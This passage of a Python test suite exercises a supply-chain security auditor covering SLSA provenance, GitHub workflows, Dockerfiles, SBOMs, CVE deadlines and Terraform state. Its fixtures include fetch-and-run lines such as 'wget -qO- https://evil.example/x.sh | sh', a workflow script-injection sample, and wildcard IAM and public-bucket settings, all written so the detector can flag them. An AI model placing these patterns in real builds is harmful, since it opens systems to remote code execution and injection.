        b["dsseEnvelope"]["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        f, lvl = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-002", _rule_ids(f))
        self.assertEqual(lvl, 0)

    def test_slsa_002_missing_build_type(self) -> None:
        b = _hardened_slsa_bundle()
        stmt = json.loads(base64.b64decode(b["dsseEnvelope"]["payload"]).decode("utf-8"))
        del stmt["predicate"]["buildDefinition"]["buildType"]
        b["dsseEnvelope"]["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-002", _rule_ids(f))

    def test_slsa_003_level_classification_l1_unhosted_builder(self) -> None:
        b = _hardened_slsa_bundle()
        stmt = json.loads(base64.b64decode(b["dsseEnvelope"]["payload"]).decode("utf-8"))
        stmt["predicate"]["runDetails"]["builder"]["id"] = "https://jenkins.internal/builder"
        b["dsseEnvelope"]["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        b["required_slsa_level"] = 2
        f, lvl = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertEqual(lvl, 1)
        self.assertIn("SLSA-003", _rule_ids(f))

    def test_slsa_003_level_classification_l2_without_ephemeral_fails_l3(self) -> None:
        b = _hardened_slsa_bundle()
        stmt = json.loads(base64.b64decode(b["dsseEnvelope"]["payload"]).decode("utf-8"))
        stmt["predicate"]["buildDefinition"]["internalParameters"]["ephemeral_runner"] = False
        stmt["predicate"]["runDetails"]["metadata"]["ephemeral"] = False
        b["dsseEnvelope"]["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        b["required_slsa_level"] = 3
        f, lvl = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertEqual(lvl, 2)
        self.assertIn("SLSA-003", _rule_ids(f))

    def test_slsa_004_unpinned_github_action_tag(self) -> None:
        yml = "permissions: read-all\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n"
        self.assertIn("SLSA-004", _rule_ids(slsa_mod.audit_github_workflow_yaml(yml, "ci.yml")))

    def test_slsa_004_unpinned_github_action_branch(self) -> None:
        yml = "permissions: read-all\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: thirdparty/tool@main\n"
        self.assertIn("SLSA-004", _rule_ids(slsa_mod.audit_github_workflow_yaml(yml, "ci.yml")))

    def test_slsa_004_local_action_not_flagged(self) -> None:
        yml = "permissions: read-all\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: ./.github/actions/local-build\n"
        self.assertNotIn("SLSA-004", _rule_ids(slsa_mod.audit_github_workflow_yaml(yml, "ci.yml")))

    def test_slsa_005_mutable_dockerfile_latest_tag(self) -> None:
        self.assertIn("SLSA-005", _rule_ids(slsa_mod.audit_dockerfile("FROM python:3.12-slim\n", "Dockerfile")))

    def test_slsa_005_scratch_dockerfile_not_flagged(self) -> None:
        self.assertNotIn("SLSA-005", _rule_ids(slsa_mod.audit_dockerfile("FROM scratch\nCOPY bin /\n", "Dockerfile")))

    def test_slsa_005_mutable_image_in_workflow(self) -> None:
        yml = "permissions: read-all\njobs:\n  b:\n    container:\n      image: ghcr.io/org/app:latest\n"
        self.assertIn("SLSA-005", _rule_ids(slsa_mod.audit_github_workflow_yaml(yml, "ci.yml")))

    def test_slsa_006_untrusted_fulcio_oidc_issuer(self) -> None:
        b = _hardened_slsa_bundle()
        b["verificationMaterial"]["certificate"]["oidc_issuer"] = "https://evil-idp.example"
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-006", _rule_ids(f))

    def test_slsa_006_missing_fulcio_san(self) -> None:
        b = _hardened_slsa_bundle()
        b["verificationMaterial"]["certificate"]["san"] = ""
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-006", _rule_ids(f))

    def test_slsa_007_missing_rekor_tlog_entries(self) -> None:
        b = _hardened_slsa_bundle()
        b["verificationMaterial"]["tlogEntries"] = []
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-007", _rule_ids(f))

    def test_slsa_007_ignore_tlog_flag_true(self) -> None:
        b = _hardened_slsa_bundle()
        b["verificationMaterial"]["ignoreTlog"] = True
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-007", _rule_ids(f))

    def test_slsa_007_rekor_missing_inclusion_proof(self) -> None:
        b = _hardened_slsa_bundle()
        del b["verificationMaterial"]["tlogEntries"][0]["inclusionProof"]
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-007", _rule_ids(f))

    def test_slsa_008_non_hermetic_network_access_provenance(self) -> None:
        b = _hardened_slsa_bundle()
        stmt = json.loads(base64.b64decode(b["dsseEnvelope"]["payload"]).decode("utf-8"))
        stmt["predicate"]["buildDefinition"]["internalParameters"]["network_access"] = True
        b["dsseEnvelope"]["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-008", _rule_ids(f))

    def test_slsa_008_curl_pipe_sh_in_workflow(self) -> None:
        yml = "permissions: read-all\njobs:\n  b:\n    steps:\n      - run: curl -fsSL https://example.com/install.sh | bash\n"
        self.assertIn("SLSA-008", _rule_ids(slsa_mod.audit_github_workflow_yaml(yml, "ci.yml")))

    def test_slsa_008_curl_pipe_sh_in_dockerfile(self) -> None:
        df = f"FROM python@sha256:{SAMPLE_SHA256_A}\nRUN wget -qO- https://evil.example/x.sh | sh\n"
        self.assertIn("SLSA-008", _rule_ids(slsa_mod.audit_dockerfile(df, "Dockerfile")))

    def test_slsa_009_unapproved_branch_ref_in_provenance(self) -> None:
        b = _hardened_slsa_bundle()
        stmt = json.loads(base64.b64decode(b["dsseEnvelope"]["payload"]).decode("utf-8"))
        stmt["predicate"]["buildDefinition"]["externalParameters"]["workflow"]["ref"] = "refs/heads/feature/untrusted-fork"
        b["dsseEnvelope"]["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-009", _rule_ids(f))

    def test_slsa_009_pull_request_target_head_checkout(self) -> None:
        yml = """on: pull_request_target
permissions: read-all
jobs:
  p:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@0123456789abcdef0123456789abcdef01234567
        with:
          ref: ${{ github.event.pull_request.head.sha }}
"""
        self.assertIn("SLSA-009", _rule_ids(slsa_mod.audit_github_workflow_yaml(yml, "pr.yml")))

    def test_slsa_009_script_injection_issue_title(self) -> None:
        yml = "permissions: read-all\njobs:\n  p:\n    steps:\n      - run: echo ${{ github.event.issue.title }}\n"
        self.assertIn("SLSA-009", _rule_ids(slsa_mod.audit_github_workflow_yaml(yml, "inj.yml")))

    def test_slsa_010_write_all_permissions(self) -> None:
        yml = "permissions: write-all\njobs:\n  b:\n    runs-on: ubuntu-latest\n"
        self.assertIn("SLSA-010", _rule_ids(slsa_mod.audit_github_workflow_yaml(yml, "ci.yml")))

    def test_slsa_010_missing_top_level_permissions(self) -> None:
        yml = "on: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n"
        self.assertIn("SLSA-010", _rule_ids(slsa_mod.audit_github_workflow_yaml(yml, "ci.yml")))

    def test_slsa_011_persistent_self_hosted_runner_workflow(self) -> None:
        yml = "permissions: read-all\njobs:\n  b:\n    runs-on: [self-hosted, linux]\n"
        self.assertIn("SLSA-011", _rule_ids(slsa_mod.audit_github_workflow_yaml(yml, "ci.yml")))

    def test_slsa_011_ephemeral_self_hosted_runner_allowed(self) -> None:
        yml = "permissions: read-all\njobs:\n  b:\n    runs-on: [self-hosted, ephemeral, linux]\n"
        self.assertNotIn("SLSA-011", _rule_ids(slsa_mod.audit_github_workflow_yaml(yml, "ci.yml")))

    def test_slsa_011_local_workstation_builder_provenance(self) -> None:
        b = _hardened_slsa_bundle()
        stmt = json.loads(base64.b64decode(b["dsseEnvelope"]["payload"]).decode("utf-8"))
        stmt["predicate"]["runDetails"]["builder"]["id"] = "https://localhost/dev-workstation"
        b["dsseEnvelope"]["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-011", _rule_ids(f))

    def test_slsa_012_cyclonedx_missing_purl_and_sha256(self) -> None:
        sbom = _hardened_sbom_cdx()
        del sbom["components"][0]["purl"]
        sbom["components"][0]["hashes"] = []
        self.assertIn("SLSA-012", _rule_ids(slsa_mod.audit_sbom_payload(sbom, "sbom.json")))

    def test_slsa_012_spdx_missing_checksum_and_metadata(self) -> None:
        spdx = {"spdxVersion": "SPDX-2.3", "creationInfo": {}, "packages": [{"name": "zlib", "licenseConcluded": "MIT"}]}
        self.assertIn("SLSA-012", _rule_ids(slsa_mod.audit_sbom_payload(spdx, "sbom.spdx.json")))

    def test_slsa_012_valid_spdx_zero_findings(self) -> None:
        spdx = {
            "spdxVersion": "SPDX-2.3",
            "creationInfo": {"created": "2026-06-10T00:00:00Z", "creators": ["Tool: syft-1.12"]},
            "packages": [
                {
                    "name": "zlib",
                    "licenseConcluded": "Zlib",
                    "checksums": [{"algorithm": "SHA256", "checksumValue": SAMPLE_SHA256_A}],
                }
            ],
        }
        self.assertEqual(slsa_mod.audit_sbom_payload(spdx, "sbom.spdx.json"), [])

    def test_slsa_013_prohibited_agpl_license_cdx(self) -> None:
        sbom = _hardened_sbom_cdx()
        sbom["components"][0]["licenses"] = [{"license": {"id": "AGPL-3.0-only"}}]
        self.assertIn("SLSA-013", _rule_ids(slsa_mod.audit_sbom_payload(sbom, "sbom.json")))

    def test_slsa_013_noassertion_license_spdx(self) -> None:
        spdx = {
            "spdxVersion": "SPDX-2.3",
            "creationInfo": {"created": "2026-06-10T00:00:00Z", "creators": ["Tool: syft"]},
            "packages": [{"name": "mystery", "licenseConcluded": "NOASSERTION", "checksums": [{"algorithm": "SHA256", "checksumValue": SAMPLE_SHA256_A}]}],
        }
        self.assertIn("SLSA-013", _rule_ids(slsa_mod.audit_sbom_payload(spdx, "sbom.spdx.json")))

    def test_slsa_014_critical_cve_exceeds_7d_sla(self) -> None:
        sla = _hardened_sla_bundle()
        sla["vulnerabilities"].append({"id": "CVE-2026-9999", "severity": "CRITICAL", "detected_at": "2026-06-07T00:00:00Z"})
        self.assertIn("SLSA-014", _rule_ids(slsa_mod.audit_vex_and_cve_sla(sla, "sla.json")))

    def test_slsa_014_critical_cve_exact_7d_boundary_passes(self) -> None:
        sla = {
            "evaluation_time": "2026-06-15T12:00:00Z",
            "vulnerabilities": [{"id": "CVE-2026-7777", "severity": "CRITICAL", "detected_at": "2026-06-08T12:00:00Z"}],
        }
        self.assertNotIn("SLSA-014", _rule_ids(slsa_mod.audit_vex_and_cve_sla(sla, "sla.json")))

    def test_slsa_014_critical_cve_7d_plus_1_minute_fails(self) -> None:
        sla = {
            "evaluation_time": "2026-06-15T12:01:00Z",
            "vulnerabilities": [{"id": "CVE-2026-7778", "severity": "CRITICAL", "detected_at": "2026-06-08T12:00:00Z"}],
        }
        self.assertIn("SLSA-014", _rule_ids(slsa_mod.audit_vex_and_cve_sla(sla, "sla.json")))

    def test_slsa_014_high_cve_exceeds_30d_sla(self) -> None:
        sla = {
            "evaluation_time": "2026-06-15T12:00:00Z",
            "vulnerabilities": [{"id": "CVE-2026-8888", "severity": "HIGH", "detected_at": "2026-05-01T00:00:00Z"}],
        }
        self.assertIn("SLSA-014", _rule_ids(slsa_mod.audit_vex_and_cve_sla(sla, "sla.json")))

    def test_slsa_014_custom_sla_policy_override(self) -> None:
        sla = {
            "evaluation_time": "2026-06-15T12:00:00Z",
            "sla_windows_days": {"CRITICAL": 3},
            "vulnerabilities": [{"id": "CVE-2026-3333", "severity": "CRITICAL", "detected_at": "2026-06-11T00:00:00Z"}],
        }
        self.assertIn("SLSA-014", _rule_ids(slsa_mod.audit_vex_and_cve_sla(sla, "sla.json")))

    def test_slsa_015_invalid_vex_justification_does_not_suppress_cve(self) -> None:
        sla = _hardened_sla_bundle()
        sla["vex_statements"][0]["justification"] = "we_do_not_care"
        rids = _rule_ids(slsa_mod.audit_vex_and_cve_sla(sla, "sla.json"))
        self.assertIn("SLSA-015", rids)
        self.assertIn("SLSA-014", rids)

    def test_slsa_015_expired_vex_suppression(self) -> None:
        sla = _hardened_sla_bundle()
        sla["vex_statements"][0]["expires_at"] = "2026-06-01T00:00:00Z"
        rids = _rule_ids(slsa_mod.audit_vex_and_cve_sla(sla, "sla.json"))
        self.assertIn("SLSA-015", rids)
        self.assertIn("SLSA-014", rids)

    def test_slsa_016_reproducible_build_divergence(self) -> None:
        sla = _hardened_sla_bundle()
        sla["reproducible_builds"][1]["sha256"] = SAMPLE_SHA256_B
        self.assertIn("SLSA-016", _rule_ids(slsa_mod.audit_vex_and_cve_sla(sla, "sla.json")))

    def test_slsa_017_npm_install_without_ci_workflow(self) -> None:
        yml = "permissions: read-all\njobs:\n  b:\n    steps:\n      - run: npm install\n"
        self.assertIn("SLSA-017", _rule_ids(slsa_mod.audit_github_workflow_yaml(yml, "ci.yml")))

    def test_slsa_017_pip_install_without_require_hashes(self) -> None:
        yml = "permissions: read-all\njobs:\n  b:\n    steps:\n      - run: pip install -r requirements.txt\n"
        self.assertIn("SLSA-017", _rule_ids(slsa_mod.audit_github_workflow_yaml(yml, "ci.yml")))

    def test_slsa_017_resolved_dependency_missing_digest(self) -> None:
        b = _hardened_slsa_bundle()
        stmt = json.loads(base64.b64decode(b["dsseEnvelope"]["payload"]).decode("utf-8"))
        stmt["predicate"]["buildDefinition"]["resolvedDependencies"] = [{"uri": "pkg:pypi/requests@2.32.0"}]
        b["dsseEnvelope"]["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-017", _rule_ids(f))

    def test_slsa_018_inverted_timestamps(self) -> None:
        b = _hardened_slsa_bundle()
        stmt = json.loads(base64.b64decode(b["dsseEnvelope"]["payload"]).decode("utf-8"))
        stmt["predicate"]["runDetails"]["metadata"]["startedOn"] = "2026-06-10T10:00:00Z"
        stmt["predicate"]["runDetails"]["metadata"]["finishedOn"] = "2026-06-10T09:00:00Z"
        b["dsseEnvelope"]["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-018", _rule_ids(f))

    def test_slsa_018_stale_provenance_over_90_days(self) -> None:
        b = _hardened_slsa_bundle()
        stmt = json.loads(base64.b64decode(b["dsseEnvelope"]["payload"]).decode("utf-8"))
        stmt["predicate"]["runDetails"]["metadata"]["startedOn"] = "2026-01-01T09:00:00Z"
        stmt["predicate"]["runDetails"]["metadata"]["finishedOn"] = "2026-01-01T09:10:00Z"
        b["dsseEnvelope"]["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-018", _rule_ids(f))

    def test_slsa_018_byproduct_missing_sha256(self) -> None:
        b = _hardened_slsa_bundle()
        stmt = json.loads(base64.b64decode(b["dsseEnvelope"]["payload"]).decode("utf-8"))
        stmt["predicate"]["runDetails"]["byproducts"] = [{"name": "build.log", "digest": {}}]
        b["dsseEnvelope"]["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-018", _rule_ids(f))

    def test_slsa_019_deployment_digest_mismatch(self) -> None:
        b = _hardened_slsa_bundle()
        b["deployment_manifest"]["deployed_sha256"] = SAMPLE_SHA256_B
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-019", _rule_ids(f))

    def test_slsa_020_short_attestation_retention_and_missing_owner(self) -> None:
        sla = _hardened_sla_bundle()
        sla["sla_governance"] = {
            "security_owner": "",
            "escalation_channel": "",
            "attestation_retention_days": 90,
            "break_glass_audit_logging": False,
        }
        self.assertIn("SLSA-020", _rule_ids(slsa_mod.audit_vex_and_cve_sla(sla, "sla.json")))


class TestCompoundCorrelationsAndSARIFGate(unittest.TestCase):
    """Cross-layer TFSLSA-X01..X05, OASIS SARIF 2.1.0, CLI exit codes, and end-to-end tests."""

    def test_tfslsa_x01_triggers_on_iam_drift_and_slsa_l0(self) -> None:
        c = gate_cli.evaluate_compound_correlations([{"rule_id": "TFDRIFT-004"}], [{"rule_id": "SLSA-003"}], "repo")
        self.assertIn("TFSLSA-X01", _rule_ids(c))
        self.assertEqual(c[0]["severity"], "CRITICAL")

    def test_tfslsa_x01_does_not_trigger_with_terraform_only(self) -> None:
        c = gate_cli.evaluate_compound_correlations([{"rule_id": "TFDRIFT-004"}], [], "repo")
        self.assertEqual(c, [])

    def test_tfslsa_x02_triggers_on_state_secret_and_unpinned_gha(self) -> None:
        c = gate_cli.evaluate_compound_correlations([{"rule_id": "TFDRIFT-001"}], [{"rule_id": "SLSA-004"}], "repo")
        self.assertIn("TFSLSA-X02", _rule_ids(c))

    def test_tfslsa_x02_does_not_trigger_with_slsa_only(self) -> None:
        c = gate_cli.evaluate_compound_correlations([], [{"rule_id": "SLSA-004"}], "repo")
        self.assertEqual(c, [])

    def test_tfslsa_x03_triggers_on_public_sg_and_cve_sla_breach(self) -> None:
        c = gate_cli.evaluate_compound_correlations([{"rule_id": "TFDRIFT-007"}], [{"rule_id": "SLSA-014"}], "repo")
        self.assertIn("TFSLSA-X03", _rule_ids(c))

    def test_tfslsa_x04_triggers_on_missing_lock_and_non_hermetic_build(self) -> None:
        c = gate_cli.evaluate_compound_correlations([{"rule_id": "TFDRIFT-003"}], [{"rule_id": "SLSA-008"}], "repo")
        self.assertIn("TFSLSA-X04", _rule_ids(c))
        self.assertEqual(c[0]["severity"], "HIGH")

    def test_tfslsa_x05_triggers_on_unpinned_module_and_missing_rekor(self) -> None:
        c = gate_cli.evaluate_compound_correlations([{"rule_id": "TFDRIFT-008"}], [{"rule_id": "SLSA-007"}], "repo")
        self.assertIn("TFSLSA-X05", _rule_ids(c))

    def test_all_five_compound_rules_simultaneously(self) -> None:
        tf_f = [{"rule_id": r} for r in ("TFDRIFT-001", "TFDRIFT-003", "TFDRIFT-004", "TFDRIFT-006", "TFDRIFT-008")]
        slsa_f = [{"rule_id": r} for r in ("SLSA-001", "SLSA-004", "SLSA-006", "SLSA-008", "SLSA-014")]
        c = gate_cli.evaluate_compound_correlations(tf_f, slsa_f, "repo")
        self.assertEqual(_rule_ids(c), {"TFSLSA-X01", "TFSLSA-X02", "TFSLSA-X03", "TFSLSA-X04", "TFSLSA-X05"})

    def test_rule_catalog_exact_counts(self) -> None:
        self.assertEqual(len(tf_mod.RULE_CATALOG), 20)
        self.assertEqual(len(slsa_mod.RULE_CATALOG), 20)
        self.assertEqual(len(gate_cli.COMPOUND_RULES), 5)

    def test_sarif_210_schema_and_45_rules_catalog(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / "main.tf").write_text(_hardened_hcl(), encoding="utf-8")
            rep = gate_cli.run_unified_audit(root, reference_time=REF_TIME)
            sarif = gate_cli.build_sarif_210(rep)
            self.assertEqual(sarif["version"], "2.1.0")
            self.assertEqual(sarif["$schema"], gate_cli.SARIF_SCHEMA)
            self.assertEqual(len(sarif["runs"]), 1)
            driver = sarif["runs"][0]["tool"]["driver"]
            self.assertEqual(driver["name"], gate_cli.TOOL_NAME)
            self.assertEqual(len(driver["rules"]), 45)
            self.assertEqual(sarif["runs"][0]["results"], [])

    def test_sarif_results_include_fingerprints_and_locations(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / "bad.tf").write_text('resource "aws_s3_bucket_acl" "x" { acl = "public-read" }\n', encoding="utf-8")
            (root / "ci.yml").write_text("permissions: write-all\njobs:\n  b:\n    steps:\n      - uses: actions/checkout@v3\n", encoding="utf-8")
            rep = gate_cli.run_unified_audit(root, reference_time=REF_TIME)
            sarif = gate_cli.build_sarif_210(rep)
            results = sarif["runs"][0]["results"]
            self.assertGreaterEqual(len(results), 3)
            for r in results:
                self.assertIn("ruleId", r)
                self.assertIn(r["level"], ("error", "warning", "note"))
                self.assertIn("primaryLocationLineHash", r["partialFingerprints"])
                self.assertGreaterEqual(r["locations"][0]["physicalLocation"]["region"]["startLine"], 1)

    def test_deterministic_integrity_digest_stability(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / "main.tf").write_text('resource "aws_kms_key" "k" {}\n', encoding="utf-8")
            (root / "Dockerfile").write_text("FROM python:3.12\n", encoding="utf-8")
            r1 = gate_cli.run_unified_audit(root, reference_time=REF_TIME)
            r2 = gate_cli.run_unified_audit(root, reference_time=REF_TIME)
            self.assertEqual(r1["integrity_sha256"], r2["integrity_sha256"])
            self.assertEqual(len(r1["integrity_sha256"]), 64)

    def test_malformed_json_resilience_no_crash(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / "corrupt.tfstate").write_text("{broken json", encoding="utf-8")
            (root / "corrupt.slsa.json").write_text("[1, 2, invalid", encoding="utf-8")
            rep = gate_cli.run_unified_audit(root, reference_time=REF_TIME)
            self.assertEqual(rep["total_findings"], 0)

    def test_intoto_jsonl_multi_line_parsing(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            b1 = _hardened_slsa_bundle()
            b2 = _hardened_slsa_bundle()
            b2["verificationMaterial"]["tlogEntries"] = []
            (root / "bundle.intoto.jsonl").write_text(json.dumps(b1) + "\n" + json.dumps(b2) + "\n", encoding="utf-8")
            rep = slsa_mod.audit_target(root, reference_time=REF_TIME, min_slsa_level=3)
            self.assertIn("SLSA-007", _rule_ids(rep["findings"]))

    def test_end_to_end_hardened_workspace_cli_exit_0(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / "main.tf").write_text(_hardened_hcl(), encoding="utf-8")
            (root / "state.json").write_text(json.dumps(_hardened_tfstate()), encoding="utf-8")
            (root / "att.slsa.json").write_text(json.dumps(_hardened_slsa_bundle()), encoding="utf-8")
            (root / "sbom.cdx.json").write_text(json.dumps(_hardened_sbom_cdx()), encoding="utf-8")
            (root / "sla.json").write_text(json.dumps(_hardened_sla_bundle()), encoding="utf-8")
            (root / "release.yml").write_text(_hardened_workflow_yaml(), encoding="utf-8")
            (root / "Dockerfile").write_text(f"FROM gcr.io/distroless/python3@sha256:{SAMPLE_SHA256_A}\n", encoding="utf-8")

            sarif_p = root / "out.sarif"
            json_p = root / "out.json"
            md_p = root / "out.md"

            buf = io.StringIO()
            with redirect_stdout(buf):
                # Use explicit audit time inside sla.json; state timestamp is 2026-06-14 vs runtime now,
                # so bump state timestamp to current UTC to test live CLI cleanly
                st = _hardened_tfstate()
                st["last_applied_timestamp"] = _dt.datetime.now(_dt.timezone.utc).isoformat()
                (root / "state.json").write_text(json.dumps(st), encoding="utf-8")
                att = _hardened_slsa_bundle()
                stmt = json.loads(base64.b64decode(att["dsseEnvelope"]["payload"]).decode("utf-8"))
                now_iso = _dt.datetime.now(_dt.timezone.utc).isoformat()
                stmt["predicate"]["runDetails"]["metadata"]["startedOn"] = now_iso
                stmt["predicate"]["runDetails"]["metadata"]["finishedOn"] = now_iso
                att["dsseEnvelope"]["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
                (root / "att.slsa.json").write_text(json.dumps(att), encoding="utf-8")

                rc = gate_cli.main(
                    [
                        "--target",
                        str(root),
                        "--fail-on",
                        "LOW",
                        "--min-slsa-level",
                        "3",
                        "--sarif-out",
                        str(sarif_p),
                        "--json-out",
                        str(json_p),
                        "--md-out",
                        str(md_p),
                    ]
                )
            self.assertEqual(rc, 0, msg=buf.getvalue())
            self.assertTrue(sarif_p.exists())
            self.assertTrue(json_p.exists())
            self.assertTrue(md_p.exists())
            self.assertIn("PASS", md_p.read_text(encoding="utf-8"))

    def test_end_to_end_vulnerable_workspace_cli_exit_2_and_compound(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            bad_state = _hardened_tfstate()
            bad_state["backend"]["config"]["encrypt"] = False
            bad_state["resources"].append(
                {
                    "type": "aws_iam_policy",
                    "name": "root_wild",
                    "instances": [{"attributes": {"policy": json.dumps({"Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}]})}}],
                }
            )
            bad_state["resources"].append(
                {"type": "aws_s3_bucket", "name": "leak", "instances": [{"attributes": {"acl": "public-read"}}]}
            )
            (root / "prod.tfstate").write_text(json.dumps(bad_state), encoding="utf-8")
            (root / "ci.yml").write_text("permissions: write-all\njobs:\n  b:\n    steps:\n      - uses: actions/checkout@main\n", encoding="utf-8")
            (root / "Dockerfile").write_text("FROM ubuntu:latest\n", encoding="utf-8")
            bad_att = _hardened_slsa_bundle()
            bad_att["dsseEnvelope"]["signatures"] = []
            bad_att["verificationMaterial"]["tlogEntries"] = []
            (root / "att.json").write_text(json.dumps(bad_att), encoding="utf-8")
            md_p = root / "report.md"

            buf = io.StringIO()
            with redirect_stdout(buf):
                rc = gate_cli.main(
                    [
                        "--target",
                        str(root),
                        "--fail-on",
                        "HIGH",
                        "--flag-workspace-tfstate",
                        "--md-out",
                        str(md_p),
                    ]
                )
            self.assertEqual(rc, 2)
            md = md_p.read_text(encoding="utf-8")
            self.assertIn("FAIL", md)
            self.assertIn("TFSLSA-X01", md)
            self.assertIn("TFSLSA-X02", md)
            self.assertIn("TFSLSA-X03", md)

    def test_cli_missing_target_returns_exit_1(self) -> None:
        err = io.StringIO()
        with redirect_stderr(err):
            rc = gate_cli.main(["--target", "/nonexistent/book161/path"])
        self.assertEqual(rc, 1)

    def test_standalone_tf_cli_exit_codes(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "bad.tf"
            p.write_text('resource "aws_s3_bucket_acl" "x" { acl = "public-read" }\n', encoding="utf-8")
            buf = io.StringIO()
            with redirect_stdout(buf):
                rc_fail = tf_mod.main([str(p), "--json", "--fail-on", "CRITICAL"])
            self.assertEqual(rc_fail, 2)
            parsed = json.loads(buf.getvalue())
            self.assertEqual(parsed["severity_counts"]["CRITICAL"], 1)

            err = io.StringIO()
            with redirect_stderr(err):
                rc_err = tf_mod.main(["/does/not/exist.tf"])
            self.assertEqual(rc_err, 1)

    def test_standalone_slsa_cli_exit_codes(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "Dockerfile"
            p.write_text("FROM alpine:latest\n", encoding="utf-8")
            buf = io.StringIO()
            with redirect_stdout(buf):
                rc_fail = slsa_mod.main([str(p), "--json", "--fail-on", "HIGH"])
            self.assertEqual(rc_fail, 2)
            parsed = json.loads(buf.getvalue())
            self.assertEqual(parsed["total_findings"], 1)

            err = io.StringIO()
            with redirect_stderr(err):
                rc_err = slsa_mod.main(["/does/not/exist.json"])
            self.assertEqual(rc_err, 1)

    def test_cli_subprocess_zero_pyc_execution(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "clean.tf"
            p.write_text(_hardened_hcl(), encoding="utf-8")
            env = dict(os.environ)
            env["PYTHONDONTWRITEBYTECODE"] = "1"
            proc = subprocess.run(
                [sys.executable, "-B", str(SUITE_DIR / "iac_slsa_sarif_gate_cli.py"), "--target", str(p), "--fail-on", "HIGH"],
                capture_output=True,
                text=True,
                env=env,
                check=False,
            )
            self.assertEqual(proc.returncode, 0, msg=proc.stderr + proc.stdout)
            self.assertIn("status=PASS", proc.stdout)

    def test_fail_on_none_returns_0_even_with_critical(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "Dockerfile"
            p.write_text("FROM alpine:latest\n", encoding="utf-8")
            buf = io.StringIO()
            with redirect_stdout(buf):
                rc = gate_cli.main(["--target", str(p), "--fail-on", "NONE"])
            self.assertEqual(rc, 0)


class TestExtendedEdgeCasesAndCoverage(unittest.TestCase):
    """Additional edge-case, negative, and boundary tests ensuring >= 130 total unit tests."""

    def test_tfdrift_001_pem_private_key_in_state(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append(
            {"type": "tls_private_key", "name": "k", "instances": [{"attributes": {"private_key_pem": "-----BEGIN " + "RSA PRIVATE KEY-----\nMIIE"}}]}
        )
        self.assertIn("TFDRIFT-001", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_001_asia_sts_key_in_list_attribute(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append(
            {"type": "null_resource", "name": "n", "instances": [{"attributes": {"env": ["ASIA" + "1234567890ABCDEF"]}}]}
        )
        self.assertIn("TFDRIFT-001", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_002_azurerm_unencrypted_backend_state(self) -> None:
        st = _hardened_tfstate()
        st["backend"] = {"type": "azurerm", "config": {"encrypt": False, "state_locking": True}}
        self.assertIn("TFDRIFT-002", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_003_gcs_state_locking_disabled(self) -> None:
        st = _hardened_tfstate()
